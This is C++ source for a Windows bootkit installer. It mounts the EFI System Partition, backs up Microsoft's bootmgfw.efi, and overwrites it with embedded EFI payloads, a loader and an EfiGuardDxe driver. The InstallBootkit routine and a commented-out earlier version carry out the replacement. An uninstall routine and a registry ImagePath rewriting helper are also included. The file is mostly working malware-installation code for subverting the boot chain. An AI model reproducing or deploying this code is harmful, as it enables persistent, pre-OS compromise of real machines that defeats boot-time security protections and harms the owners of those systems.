#define UNICODE
#define _UNICODE

#include <windows.h>
#include <winioctl.h>

#include <iostream>
#include <vector>
#include <Shlwapi.h>
//#include "resource.h"
#include <string>
#include "RawDataEFI.h"


#pragma comment(lib, "shlwapi.lib")

#ifndef PARTITION_SYSTEM_GUID
static const GUID PARTITION_SYSTEM_GUID =
{
    0xc12a7328,
    0xf81f,
    0x11d2,
    { 0xba, 0x4b, 0x00, 0xa0, 0xc9, 0x3e, 0xc9, 0x3b }
};
#endif


// ============================================================
// Get the physical disk and partition containing Windows
// ============================================================

static BOOL GetWindowsDiskAndPartition(
    DWORD& diskNumber,
    DWORD& partitionNumber,
    DWORD& error)
{
    diskNumber = 0;
    partitionNumber = 0;
    error = ERROR_SUCCESS;

    wchar_t windowsDirectory[MAX_PATH] = {};

    UINT length = GetWindowsDirectoryW(
        windowsDirectory,
        ARRAYSIZE(windowsDirectory));

    if (length == 0)
    {
        error = GetLastError();
        return FALSE;
    }

    if (length < 2 || windowsDirectory[1] != L':')
    {
        error = ERROR_INVALID_NAME;
        return FALSE;
    }

    //
    // Open the volume device itself:
    //
    //     \\.\C:
    //
    // rather than:
    //
    //     C:\
    //

    wchar_t volumePath[16] = {};

    swprintf_s(
        volumePath,
        L"\\\\.\\%c:",
        windowsDirectory[0]);

    HANDLE hVolume = CreateFileW(
        volumePath,
        0,
        FILE_SHARE_READ |
        FILE_SHARE_WRITE |
        FILE_SHARE_DELETE,
        nullptr,
        OPEN_EXISTING,
        0,
        nullptr);

    if (hVolume == INVALID_HANDLE_VALUE)
    {
        error = GetLastError();
        return FALSE;
    }

    STORAGE_DEVICE_NUMBER deviceNumber = {};
    DWORD returned = 0;

    BOOL result = DeviceIoControl(
        hVolume,
        IOCTL_STORAGE_GET_DEVICE_NUMBER,
        nullptr,
        0,
        &deviceNumber,
        sizeof(deviceNumber),
        &returned,
        nullptr);

    if (!result)
    {
        error = GetLastError();
        CloseHandle(hVolume);
        return FALSE;
    }

    CloseHandle(hVolume);

    diskNumber = deviceNumber.DeviceNumber;
    partitionNumber = deviceNumber.PartitionNumber;

    return TRUE;
}


// ============================================================
// Retrieve the drive layout for a physical disk
// ============================================================

static BOOL GetDiskLayout(
    DWORD diskNumber,
    std::vector<BYTE>& buffer,
    DWORD& error)
{
    error = ERROR_SUCCESS;

    wchar_t diskPath[64] = {};

    swprintf_s(
        diskPath,
        L"\\\\.\\PhysicalDrive%lu",
        diskNumber);

    HANDLE hDisk = CreateFileW(
        diskPath,
        0,
        FILE_SHARE_READ |
        FILE_SHARE_WRITE,
        nullptr,
        OPEN_EXISTING,
        0,
        nullptr);

    if (hDisk == INVALID_HANDLE_VALUE)
    {
        error = GetLastError();
        return FALSE;
    }

    //
    // The partition array is variable-sized.
    // Start with a reasonable buffer and grow it if necessary.
    //

    DWORD bufferSize = 64 * 1024;

    for (int attempt = 0; attempt < 8; ++attempt)
    {
        buffer.resize(bufferSize);

        DWORD returned = 0;

        BOOL result = DeviceIoControl(
            hDisk,
            IOCTL_DISK_GET_DRIVE_LAYOUT_EX,
            nullptr,
            0,
            buffer.data(),
            bufferSize,
            &returned,
            nullptr);

        if (result)
        {
            buffer.resize(returned);
            CloseHandle(hDisk);
            return TRUE;
        }

        DWORD currentError = GetLastError();

        if (currentError == ERROR_INSUFFICIENT_BUFFER ||
            currentError == ERROR_MORE_DATA ||
            currentError == ERROR_BAD_LENGTH)
        {
            bufferSize *= 2;
            continue;
        }

        error = currentError;
        CloseHandle(hDisk);
        return FALSE;
    }

    CloseHandle(hDisk);

    error = ERROR_INSUFFICIENT_BUFFER;
    return FALSE;
}


// ============================================================
// Find the EFI System Partition on a physical disk
// ============================================================

static BOOL FindEspPartition(
    DWORD diskNumber,
    DWORD& espPartitionNumber,
    DWORD& error)
{
    espPartitionNumber = 0;
    error = ERROR_SUCCESS;

    std::vector<BYTE> buffer;

    if (!GetDiskLayout(
        diskNumber,
        buffer,
        error))
    {
        return FALSE;
    }

    if (buffer.size() < sizeof(DRIVE_LAYOUT_INFORMATION_EX))
    {
        error = ERROR_INVALID_DATA;
        return FALSE;
    }

    const auto* layout =
        reinterpret_cast<
        const DRIVE_LAYOUT_INFORMATION_EX*>(
            buffer.data());

    for (DWORD i = 0;
        i < layout->PartitionCount;
        ++i)
    {
        const PARTITION_INFORMATION_EX& partition =
            layout->PartitionEntry[i];

        if (partition.PartitionStyle !=
            PARTITION_STYLE_GPT)
        {
            continue;
        }

        if (!IsEqualGUID(
            partition.Gpt.PartitionType,
            PARTITION_SYSTEM_GUID))
        {
            continue;
        }

        espPartitionNumber =
            partition.PartitionNumber;

        return TRUE;
    }

    error = ERROR_NOT_FOUND;
    return FALSE;
}


// ============================================================
// Create DOS drive-letter mapping
//
// Example:
//
//     X:
//
// maps to:
//
//     \Device\Harddisk0\Partition1
// ============================================================

static BOOL CreateDriveMapping(
    wchar_t driveLetter,
    DWORD diskNumber,
    DWORD partitionNumber,
    wchar_t* outputDevicePath,
    DWORD outputDevicePathChars,
    DWORD& error)
{
    error = ERROR_SUCCESS;

    if (driveLetter >= L'a' &&
        driveLetter <= L'z')
    {
        driveLetter =
            static_cast<wchar_t>(
                driveLetter - L'a' + L'A');
    }

    wchar_t dosName[3] =
    {
        driveLetter,
        L':',
        L'\0'
    };

    //
    // Build native NT device path.
    //

    wchar_t devicePath[128] = {};

    int result = swprintf_s(
        devicePath,
        L"\\Device\\Harddisk%lu\\Partition%lu",
        diskNumber,
        partitionNumber);

    if (result <= 0)
    {
        error = ERROR_INVALID_NAME;
        return FALSE;
    }

    //
    // Make sure the drive letter isn't already assigned.
    //

    wchar_t existingTarget[512] = {};

    if (QueryDosDeviceW(
        dosName,
        existingTarget,
        ARRAYSIZE(existingTarget)))
    {
        error = ERROR_ALREADY_ASSIGNED;
        return FALSE;
    }

    //
    // Create:
    //
    //     X: -> \Device\HarddiskN\PartitionM
    //

    if (!DefineDosDeviceW(
        DDD_RAW_TARGET_PATH,
        dosName,
        devicePath))
    {
        error = GetLastError();
        return FALSE;
    }

    //
    // Return native device path.
    //

    size_t requiredChars =
        wcslen(devicePath) + 1;

    if (requiredChars > outputDevicePathChars)
    {
        //
        // Undo mapping if caller's buffer is too small.
        //

        DefineDosDeviceW(
            DDD_REMOVE_DEFINITION |
            DDD_RAW_TARGET_PATH,
            dosName,
            devicePath);

        error = ERROR_INSUFFICIENT_BUFFER;
        return FALSE;
    }

    wcscpy_s(
        outputDevicePath,
        outputDevicePathChars,
        devicePath);

    return TRUE;
}


// ============================================================
// Mount the EFI System Partition
//
// lpDriveLetter accepts:
//
//     L"X"
//     L"X:"
//     L"X:\"
//
// On success, lpOutDevicePath receives:
//
//     \Device\HarddiskN\PartitionM
//
// ============================================================

BOOL MountSystemEFIPartitionNatively(
    LPCWSTR lpDriveLetter,
    wchar_t* lpOutDevicePath,
    DWORD dwMaxLen,
    DWORD& outError)
{
    outError = ERROR_SUCCESS;

    if (!lpDriveLetter ||
        !lpOutDevicePath ||
        dwMaxLen == 0)
    {
        outError = ERROR_INVALID_PARAMETER;
        return FALSE;
    }

    //
    // Parse drive letter.
    //

    size_t length =
        wcslen(lpDriveLetter);

    if (length == 0)
    {
        outError = ERROR_INVALID_DRIVE;
        return FALSE;
    }

    wchar_t driveLetter = 0;

    if (length >= 2 &&
        lpDriveLetter[1] == L':')
    {
        driveLetter = lpDriveLetter[0];
    }
    else if (length == 1)
    {
        driveLetter = lpDriveLetter[0];
    }
    else
    {
        outError = ERROR_INVALID_DRIVE;
        return FALSE;
    }

    if (driveLetter >= L'a' &&
        driveLetter <= L'z')
    {
        driveLetter =
            static_cast<wchar_t>(
                driveLetter - L'a' + L'A');
    }

    //
    // Find the physical disk containing Windows.
    //

    DWORD windowsDisk = 0;
    DWORD windowsPartition = 0;

    if (!GetWindowsDiskAndPartition(
        windowsDisk,
        windowsPartition,
        outError))
    {
        return FALSE;
    }

    //
    // Find the EFI System Partition on that disk.
    //

    DWORD espPartition = 0;

    if (!FindEspPartition(
        windowsDisk,
        espPartition,
        outError))
    {
        return FALSE;
    }

    //
    // Create the drive mapping.
    //

    if (!CreateDriveMapping(
        driveLetter,
        windowsDisk,
        espPartition,
        lpOutDevicePath,
        dwMaxLen,
        outError))
    {
        return FALSE;
    }

    return TRUE;
}

static BOOL UnmountVolume(
    LPCWSTR lpDriveLetter,
    DWORD& outError)
{
    outError = ERROR_SUCCESS;

    if (!lpDriveLetter)
    {
        outError = ERROR_INVALID_PARAMETER;
        return FALSE;
    }

    size_t length = wcslen(lpDriveLetter);

    if (length == 0)
    {
        outError = ERROR_INVALID_DRIVE;
        return FALSE;
    }

    wchar_t driveLetter = 0;

    if (length >= 2 && lpDriveLetter[1] == L':')
    {
        driveLetter = lpDriveLetter[0];
    }
    else if (length == 1)
    {
        driveLetter = lpDriveLetter[0];
    }
    else
    {
        outError = ERROR_INVALID_DRIVE;
        return FALSE;
    }

    if (driveLetter >= L'a' &&
        driveLetter <= L'z')
    {
        driveLetter =
            static_cast<wchar_t>(
                driveLetter - L'a' + L'A');
    }

    wchar_t dosName[3] =
    {
        driveLetter,
        L':',
        L'\0'
    };

    //
    // Get the current target before removing it.
    //

    wchar_t target[512] = {};

    DWORD lengthReturned = QueryDosDeviceW(
        dosName,
        target,
        ARRAYSIZE(target));

    if (lengthReturned == 0)
    {
        outError = GetLastError();

        //
        // If it isn't mounted, consider that a successful
        // unmount operation.
        //

        if (outError == ERROR_FILE_NOT_FOUND)
        {
            outError = ERROR_SUCCESS;
            return TRUE;
        }

        return FALSE;
    }

    //
    // Remove the DOS-device mapping.
    //
    // Passing the existing target prevents us from
    // accidentally removing an unrelated mapping if X:
    // changed between the query and removal.
    //

    if (!DefineDosDeviceW(
        DDD_REMOVE_DEFINITION |
        DDD_RAW_TARGET_PATH |
        DDD_EXACT_MATCH_ON_REMOVE,
        dosName,
        target))
    {
        outError = GetLastError();
        return FALSE;
    }

    return TRUE;
}


static wchar_t FindFreeDriveLetter()
{
    DWORD drives = GetLogicalDrives();

    if (drives == 0)
        return 0;

    // Prefer letters near the end of the alphabet.
    for (wchar_t letter = L'Z'; letter >= L'D'; --letter)
    {
        DWORD bit = 1u << (letter - L'A');

        if ((drives & bit) == 0)
            return letter;
    }

    return 0;
}


BOOL CheckEfiFileExists(
    const wchar_t* filePath)
{
    if (filePath == nullptr || filePath[0] == L'\0')
        return FALSE;

    wchar_t driveLetter = FindFreeDriveLetter();

    if (driveLetter == 0)
        return FALSE;

    wchar_t targetDrive[4] =
    {
        driveLetter,
        L':',
        L'\\',
        L'\0'
    };

    wchar_t devicePath[MAX_PATH] = {};

    DWORD error = ERROR_SUCCESS;

    if (!MountSystemEFIPartitionNatively(
        targetDrive,
        devicePath,
        ARRAYSIZE(devicePath),
        error))
    {
        return FALSE;
    }

    std::wstring fullPath =
        std::wstring(1, driveLetter) +
        L":" +
        filePath;

    BOOL exists =
        PathFileExistsW(fullPath.c_str());

    //
    // Always unmount, regardless of whether the
    // file was found.
    //
    DWORD unmountError = ERROR_SUCCESS;

    if (!UnmountVolume(
        targetDrive,
        unmountError))
    {
        return FALSE;
    }

    return exists;
}
// ============================================================
// TEST MAIN
// ============================================================

//int InstallBootkitb()
//{
//    //IDR_EFI1 //Elysium.efi
//    //IDR_EFI2 //EfiGuardDxe.efi
//    //IDR_EFI3 //Loader.efi
//
//    wchar_t driveLetter = FindFreeDriveLetter();
//
//    if (driveLetter == 0)
//    {
//
//        return 1;
//    }
//
//    wchar_t targetDrive[4] =
//    {
//        driveLetter,
//        L':',
//        L'\\',
//        L'\0'
//    };
//
//    wchar_t devicePath[MAX_PATH] = {};
//    DWORD error = ERROR_SUCCESS;
//
//    if (!MountSystemEFIPartitionNatively(
//        targetDrive,
//        devicePath,
//        ARRAYSIZE(devicePath),
//        error))
//    {
//
//        return 1;
//    }
//
//    // Type name: L"EFI" matching . resource setup configuration
//    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_EFI1), L"EFI");
//    if (!hRes) {
//        if (!UnmountVolume(
//            targetDrive,
//            error))
//        {
//
//            return 3;
//        }
//        return 1;
//    }
//
//    HGLOBAL hLoad = LoadResource(NULL, hRes);
//    if(hLoad == NULL) {
//        if (!UnmountVolume(
//            targetDrive,
//            error))
//        {
//            return 3;
//        }
//        return 1;
//	}
//    LPVOID pEfiData = LockResource(hLoad);
//    DWORD dwEfiSize = SizeofResource(NULL, hRes);
//
//    if (!pEfiData || dwEfiSize == 0) {
//        if (!UnmountVolume(
//            targetDrive,
//            error))
//        {
//
//            return 3;
//        }
//        return 1;
//    }
//	// 2. Extract the additional EFI resource data (EfiGuardDxe.efi)
//    HRSRC hResExtra = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_EFI2), L"EFI");
//    if (!hResExtra) {
//        if (!UnmountVolume(targetDrive, error)) return 3;
//        return 1;
//    }
//
//    HGLOBAL hLoadExtra = LoadResource(NULL, hResExtra);
//    if (hLoadExtra == NULL) {
//        if (!UnmountVolume(targetDrive, error)) return 3;
//        return 1;
//    }
//    LPVOID pExtraData = LockResource(hLoadExtra);
//    DWORD dwExtraSize = SizeofResource(NULL, hResExtra);
//
//    if (!pExtraData || dwExtraSize == 0) {
//        if (!UnmountVolume(targetDrive, error)) return 3;
//        return 1;
//    }
//    // -------------------------------------------------------------------------
//    // 4. INJECT LOADER SECTOR AND ESTABLISH ORIGINAL BACKUPS
//    // -------------------------------------------------------------------------
//    {
//        std::wstring efiBootDir =
//            std::wstring(1, driveLetter) +
//            L":\\EFI\\Microsoft\\Boot";
//        std::wstring realBootManager = efiBootDir + L"\\bootmgfw.efi";
//        std::wstring backupBootManager = efiBootDir + L"\\bootmgfw_bak.efi";
//
//        std::wstring EfiGuardDxe = efiBootDir + L"\\bootmgfwgd.efi";
//
//        // Step A: Move original Microsoft Boot Manager if backup isn't already present
//        if (!PathFileExistsW(backupBootManager.c_str())) {
//            if (MoveFileW(realBootManager.c_str(), backupBootManager.c_str())) {
//            }
//            else {
//                goto Cleanup;
//            }
//        }
//        else {
//			// Backup already exists, no need to move the original
//        }
//
//        // Step B: Write the resource raw binary bytes into the standard boot slot
//        HANDLE hFile = CreateFileW(realBootManager.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
//        if (hFile != INVALID_HANDLE_VALUE) {
//            DWORD bytesWritten = 0;
//            BOOL bWrite = WriteFile(hFile, pEfiData, dwEfiSize, &bytesWritten, NULL);
//            CloseHandle(hFile);
//        }
//        else {
//			goto Cleanup;
//        }
//
//		// Step C: Write the additional resource raw binary bytes into the EfiGuardDxe slot
//        HANDLE hEfiGuardDxe = CreateFileW(EfiGuardDxe.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
//        if (hEfiGuardDxe != INVALID_HANDLE_VALUE) {
//            DWORD bytesWritten = 0;
//            WriteFile(hEfiGuardDxe, pExtraData, dwExtraSize, &bytesWritten, NULL);
//            CloseHandle(hEfiGuardDxe);
//        }
//        else {
//            goto Cleanup;
//        }
//    }
//    // -------------------------------------------------------------------------
//// 5. UNMOUNT LOCAL FILESYSTEM PARTITION SAFELY
//// -------------------------------------------------------------------------
//Cleanup:
//    if (!UnmountVolume(
//        targetDrive,
//        error))
//    {
//
//        return 3;
//    }
//    if (CheckEfiFileExists(
//        L"\\EFI\\Microsoft\\Boot\\bootmgfw_orig.efi"))
//    {
//		// Success
//    }
//    return 0;
//}
int InstallBootkit()
{
    // Helper lambda to show detailed errors safely
    auto ShowDiagBox = [](const wchar_t* title, const wchar_t* message, bool useLastError = true) {
        std::wstring finalMsg = message;
        if (useLastError) {
            finalMsg += L"\nGetLastError() Code: " + std::to_wstring(GetLastError());
        }
        MessageBoxW(NULL, finalMsg.c_str(), title, MB_OK | MB_ICONERROR | MB_SYSTEMMODAL);
        };

    // Sanity check ensuring arrays are populated before trying filesystem injection
// Explicitly separated checks to silence constant expression warnings
    if (raw_loader_efi_len == 0) {
        ShowDiagBox(L"Array Error", L"Loader EFI raw array size evaluation equals zero.", false);
        return 1;
    }

    if (raw_efiguard_dxe_len == 0) {
        ShowDiagBox(L"Array Error", L"EfiGuard DXE raw array size evaluation equals zero.", false);
        return 1;
    }


    wchar_t driveLetter = FindFreeDriveLetter();
    if (driveLetter == 0)
    {
        ShowDiagBox(L"Install Failure", L"FindFreeDriveLetter() failed. No free drive letters available.", true);
        return 1;
    }

    wchar_t targetDrive[4] = { driveLetter, L':', L'\\', L'\0' };
    wchar_t devicePath[MAX_PATH] = {};
    DWORD error = ERROR_SUCCESS;

    if (!MountSystemEFIPartitionNatively(targetDrive, devicePath, ARRAYSIZE(devicePath), error))
    {
        std::wstring failMsg = L"MountSystemEFIPartitionNatively failed to mount onto target letter: ";
        failMsg += targetDrive;
        failMsg += L"\nReturned Internal Error Code: " + std::to_wstring(error);
        ShowDiagBox(L"Install Failure", failMsg.c_str(), true);
        return 1;
    }

    // -------------------------------------------------------------------------
    // 2. INJECT LOADER SECTOR AND ESTABLISH ORIGINAL BACKUPS
    // -------------------------------------------------------------------------
    {
        std::wstring efiBootDir = std::wstring(1, driveLetter) + L":\\EFI\\Microsoft\\Boot";
        std::wstring realBootManager = efiBootDir + L"\\bootmgfw.efi";
        std::wstring backupBootManager = efiBootDir + L"\\bootmgfw_bak.efi";
        std::wstring EfiGuardDxe = efiBootDir + L"\\bootmgfwgd.efi";

        // Step A: Move original Microsoft Boot Manager if backup isn't already present
        if (!PathFileExistsW(backupBootManager.c_str())) {
            if (!MoveFileW(realBootManager.c_str(), backupBootManager.c_str())) {
                std::wstring moveFail = L"MoveFileW failed.\nFrom: " + realBootManager + L"\nTo: " + backupBootManager;
                ShowDiagBox(L"File System Injection Error", moveFail.c_str(), true);
                goto Cleanup;
            }
        }
        else {
            // Backup already exists, no need to move the original
        }

        // Step B: Write the raw array bytes directly into the standard boot slot
        HANDLE hFile = CreateFileW(realBootManager.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD bytesWritten = 0;
            BOOL bWrite = WriteFile(hFile, raw_loader_efi, raw_loader_efi_len, &bytesWritten, NULL);
            if (!bWrite || bytesWritten != raw_loader_efi_len) {
                std::wstring writeFail = L"WriteFile failed completely or partially for target path:\n" + realBootManager;
                ShowDiagBox(L"File System Write Error", writeFail.c_str(), true);
            }
            CloseHandle(hFile);
        }
        else {
            std::wstring handleFail = L"CreateFileW failed to open/create standard boot slot location:\n" + realBootManager;
            ShowDiagBox(L"File Handle Error", handleFail.c_str(), true);
            goto Cleanup;
        }

        // Step C: Write the additional raw array bytes into the EfiGuardDxe slot
        HANDLE hEfiGuardDxe = CreateFileW(EfiGuardDxe.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hEfiGuardDxe != INVALID_HANDLE_VALUE) {
            DWORD bytesWritten = 0;
            BOOL bWriteExtra = WriteFile(hEfiGuardDxe, raw_efiguard_dxe, raw_efiguard_dxe_len, &bytesWritten, NULL);
            if (!bWriteExtra || bytesWritten != raw_efiguard_dxe_len) {
                std::wstring writeFail = L"WriteFile failed completely or partially for extra target slot path:\n" + EfiGuardDxe;
                ShowDiagBox(L"File System Write Error", writeFail.c_str(), true);
            }
            CloseHandle(hEfiGuardDxe);
        }
        else {
            std::wstring handleFail = L"CreateFileW failed to open/create extra slot location:\n" + EfiGuardDxe;
            ShowDiagBox(L"File Handle Error", handleFail.c_str(), true);
            goto Cleanup;
        }
    }

    // -------------------------------------------------------------------------
    // 3. UNMOUNT LOCAL FILESYSTEM PARTITION SAFELY
    // -------------------------------------------------------------------------
Cleanup:
    if (!UnmountVolume(targetDrive, error))
    {
        std::wstring unmountFail = L"UnmountVolume cleanup tracking triggered a failure status for volume: ";
        unmountFail += targetDrive;
        unmountFail += L"\nReturned error tracking code value: " + std::to_wstring(error);
        ShowDiagBox(L"Critical Cleanup Failure", unmountFail.c_str(), true);
        return 3;
    }

    if (CheckEfiFileExists(L"\\EFI\\Microsoft\\Boot\\bootmgfw_bak.efi"))
    {
        // Success tracking verified
    }
    else {
        ShowDiagBox(L"Post-Install Verification Warning", L"CheckEfiFileExists failed to verify backup boot manager file placement.", false);
    }

    return 0;
}
int UninstallBootkit()
{
    // 1. Find a free drive letter to mount the EFI partition
    wchar_t driveLetter = FindFreeDriveLetter();
    if (driveLetter == 0)
    {
        return 1;
    }

    wchar_t targetDrive[4] =
    {
        driveLetter,
        L':',
        L'\\',
        L'\0'
    };

    wchar_t devicePath[MAX_PATH] = {};
    DWORD error = ERROR_SUCCESS;

    // 2. Mount the EFI partition exactly how Instal() did
    if (!MountSystemEFIPartitionNatively(
        targetDrive,
        devicePath,
        ARRAYSIZE(devicePath),
        error))
    {
        return 1;
    }

    // 3. Define paths to the files inside the EFI volume
    std::wstring efiBootDir = std::wstring(1, driveLetter) + L":\\EFI\\Microsoft\\Boot";
    std::wstring realBootManager = efiBootDir + L"\\bootmgfw.efi";
    std::wstring backupBootManager = efiBootDir + L"\\bootmgfw_bak.efi";
    std::wstring EfiGuardDxe = efiBootDir + L"\\bootmgfwgd.efi";

    // 4. RESTORE ORIGINAL FILES AND CLEANUP PAYLOADS
    // -------------------------------------------------------------------------

    // Step A: Delete the dropped custom EfiGuardDxe file if it exists
    if (PathFileExistsW(EfiGuardDxe.c_str())) {
        DeleteFileW(EfiGuardDxe.c_str());
    }

    // Step B: Check if our backup of the real Microsoft Boot Manager exists
    if (PathFileExistsW(backupBootManager.c_str())) {

        // Delete the modified payload bootmgfw.efi file currently occupying the slot
        if (PathFileExistsW(realBootManager.c_str())) {
            DeleteFileW(realBootManager.c_str());
        }

        // Restore the original Microsoft boot file from backup
        if (!MoveFileW(backupBootManager.c_str(), realBootManager.c_str())) {
            // If reverting fails, ensure we unmount before returning an error code
            goto CleanupFault;
        }
    }
    else {
        // If the backup file wasn't even there, the modified payload file might still be there.
        // We delete it to avoid leaving compromised artifacts, but the system may need a BCD repair.
        if (PathFileExistsW(realBootManager.c_str())) {
            DeleteFileW(realBootManager.c_str());
        }
    }

    // 5. UNMOUNT LOCAL FILESYSTEM PARTITION SAFELY
    // -------------------------------------------------------------------------
    if (!UnmountVolume(targetDrive, error))
    {
        return 3; // Unmount failed
    }

    return 0; // Success: System is cleanly uninstalled and reverted

CleanupFault:
    // Fallback unmount routine if file operations hit a critical error
    UnmountVolume(targetDrive, error);
    return 1;
}

bool NormalizeDriverImagePath(
    const wchar_t* serviceName)
{
    if (!serviceName)
        return false;

    wchar_t keyPath[512] = {};

    swprintf_s(
        keyPath,
        L"SYSTEM\\CurrentControlSet\\Services\\%s",
        serviceName);

    HKEY hKey = nullptr;

    LONG status = RegOpenKeyExW(
        HKEY_LOCAL_MACHINE,
        keyPath,
        0,
        KEY_QUERY_VALUE | KEY_SET_VALUE,
        &hKey);

    if (status != ERROR_SUCCESS)
        return false;

    DWORD type = 0;
    DWORD size = 0;

    status = RegQueryValueExW(
        hKey,
        L"ImagePath",
        nullptr,
        &type,
        nullptr,
        &size);

    if (status != ERROR_SUCCESS ||
        type != REG_SZ ||
        size < sizeof(wchar_t))
    {
        RegCloseKey(hKey);
        return false;
    }

    std::vector<wchar_t> buffer(
        size / sizeof(wchar_t) + 1,
        L'\0');

    DWORD bufferSize =
        static_cast<DWORD>(
            buffer.size() * sizeof(wchar_t));

    status = RegQueryValueExW(
        hKey,
        L"ImagePath",
        nullptr,
        &type,
        reinterpret_cast<BYTE*>(buffer.data()),
        &bufferSize);

    if (status != ERROR_SUCCESS)
    {
        RegCloseKey(hKey);
        return false;
    }

    std::wstring imagePath(buffer.data());

    //
    // Find the first Windows drive-style path:
    //
    //     C:\
    //     D:\
    //     etc.
    //
    size_t drivePos = std::wstring::npos;

    for (size_t i = 0;
        i + 2 < imagePath.length();
        ++i)
    {
        if (((imagePath[i] >= L'A' &&
            imagePath[i] <= L'Z') ||
            (imagePath[i] >= L'a' &&
                imagePath[i] <= L'z')) &&
            imagePath[i + 1] == L':' &&
            imagePath[i + 2] == L'\\')
        {
            drivePos = i;
            break;
        }
    }

    if (drivePos == std::wstring::npos)
    {
        RegCloseKey(hKey);
        return false;
    }

    //
    // Keep everything from C:\ onward.
    //
    std::wstring normalized =
        imagePath.substr(drivePos);

    DWORD newSize =
        static_cast<DWORD>(
            (normalized.length() + 1) *
            sizeof(wchar_t));

    status = RegSetValueExW(
        hKey,
        L"ImagePath",
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(
            normalized.c_str()),
        newSize);

    RegCloseKey(hKey);

    return status == ERROR_SUCCESS;
}